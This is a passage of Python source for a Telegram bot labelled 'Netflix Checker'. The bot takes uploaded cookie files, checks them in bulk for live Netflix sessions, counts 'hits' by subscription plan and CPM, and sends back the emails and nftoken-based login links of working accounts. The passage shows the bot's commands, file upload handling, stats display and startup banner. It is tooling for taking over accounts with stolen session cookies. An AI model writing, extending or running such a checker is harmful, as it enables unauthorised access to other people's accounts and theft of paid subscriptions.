📊 Progress: <code>{stats['processed']}/{stats['total']}</code>
🚀 CPM: <code>{stats['cpm']:,}</code>
⏱️ Elapsed: <code>{stats['elapsed']}</code>

💎 Hits: <code>{stats['hits']}</code>
🆓 Free: <code>{stats['free']}</code>
❌ Bad: <code>{stats['bad']}</code>
"""
        await message.reply(text, parse_mode=ParseMode.HTML)
    
    async def cmd_stats(self, client: Client, message: Message):
        stats = self._get_stats()
        text = f"""
📈 <b>Statistics</b>

✅ Hits: <code>{stats['hits']}</code>
🆓 Free: <code>{stats['free']}</code>
❌ Bad: <code>{stats['bad']}</code>
⚠️ Errors: <code>{stats['errors']}</code>

<b>Plans:</b>
• Premium: <code>{stats['plans']['Premium']}</code>
• Standard: <code>{stats['plans']['Standard']}</code>
• Standard With Ads: <code>{stats['plans']['Standard With Ads']}</code>
• Basic: <code>{stats['plans']['Basic']}</code>
• Mobile: <code>{stats['plans']['Mobile']}</code>
• Free: <code>{stats['plans']['Free']}</code>

🟢 Active Subs: <code>{stats['active_subs']}</code>
"""
        await message.reply(text, parse_mode=ParseMode.HTML)
    
    async def cmd_hits(self, client: Client, message: Message):
        async with self.db.db.execute(
            "SELECT email, country, plan, nftoken FROM hits ORDER BY created_at DESC LIMIT 5"
        ) as cursor:
            rows = await cursor.fetchall()
        
        if not rows:
            await message.reply("📭 No hits yet")
            return
        
        for email, country, plan, nftoken in rows:
            text = f"📧 <code>{email}</code>\n🌍 {country} | 📦 {plan}"
            if nftoken:
                text += f"\n🔑 <a href='https://netflix.com/?nftoken={nftoken}'>Login</a>"
            await message.reply(text, parse_mode=ParseMode.HTML)
    
    async def cmd_stop(self, client: Client, message: Message):
        self.stats["running"] = False
        while not self.queue.empty():
            try:
                self.queue.get_nowait()
            except:
                break
        await message.reply("🛑 Stopped")
    
    async def cmd_config(self, client: Client, message: Message):
        text = f"""
⚙️ <b>VPS Config</b>

<b>Specs:</b>
• CPU: {VPS['cpu_cores']} cores
• RAM: {VPS['ram_gb']}GB
• Network: {VPS['network_mbps']}Mbps

<b>Optimized:</b>
• Threads: {DEFAULT_THREADS}
• Concurrent: {MAX_CONCURRENT}
• Memory Limit: {VPS['memory_limit_mb']}MB
• Est. CPM: {ESTIMATED_CPM:,}

<b>Version:</b> {APP_VERSION}
"""
        await message.reply(text, parse_mode=ParseMode.HTML)
    
    async def cmd_menu(self, client: Client, message: Message):
        keyboard = InlineKeyboardMarkup([
            [InlineKeyboardButton("▶️ Start", callback_data="check"),
             InlineKeyboardButton("⏹ Stop", callback_data="stop")],
            [InlineKeyboardButton("📊 Stats", callback_data="stats"),
             InlineKeyboardButton("⚙️ Config", callback_data="config")]
        ])
        await message.reply("<b>Menu</b>", parse_mode=ParseMode.HTML, reply_markup=keyboard)
    
    async def handle_document(self, client: Client, message: Message):
        doc = message.document
        if not doc.file_name.endswith(('.txt', '.json')):
            await message.reply("❌ Only .txt or .json")
            return
        
        msg = await message.reply("📥 Downloading...")
        
        try:
            file_path = await message.download()
            dest = COOKIES_FOLDER / doc.file_name
            shutil.move(file_path, dest)
            
            await msg.edit(
                f"✅ <b>Uploaded:</b> <code>{doc.file_name}</code>\n"
                f"Use /check to process or /analyze to test",
                parse_mode=ParseMode.HTML
            )
        except Exception as e:
            await msg.edit(f"❌ Error: {str(e)[:100]}")
    
    async def handle_callback(self, client: Client, callback: CallbackQuery):
        await callback.answer()
        
        if callback.data == "check":
            await self.cmd_check(client, callback.message)
        elif callback.data == "stats":
            await self.cmd_stats(client, callback.message)
        elif callback.data == "config":
            await self.cmd_config(client, callback.message)
        elif callback.data == "stop":
            await self.cmd_stop(client, callback.message)
    
    async def run(self):
        await self.initialize()
        
        print(f"""
    ╔══════════════════════════════════════════════════════════════╗
    ║   Netflix Checker v{APP_VERSION}                              ║
    ║   Pyrogram MTProto │ {VPS['cpu_cores']} CPU │ {VPS['ram_gb']}GB RAM │ {VPS['network_mbps']}Mbps ║
    ╚══════════════════════════════════════════════════════════════╝
        """)
        
        await self.app.start()
        await idle()
        await self.app.stop()

# ==================== ENTRY ====================
async def main():
    if not all([API_ID, API_HASH, BOT_TOKEN]):
        print("❌ Missing API_ID, API_HASH, or BOT_TOKEN in .env")
        print("Get from: https://my.telegram.org")
        return
    
    bot = NetflixBot()
    
    try:
        await bot.run()
    except KeyboardInterrupt:
        await bot.dashboard.stop()
        print("\n🛑 Stopped")

if __name__ == "__main__":
    asyncio.run(main())
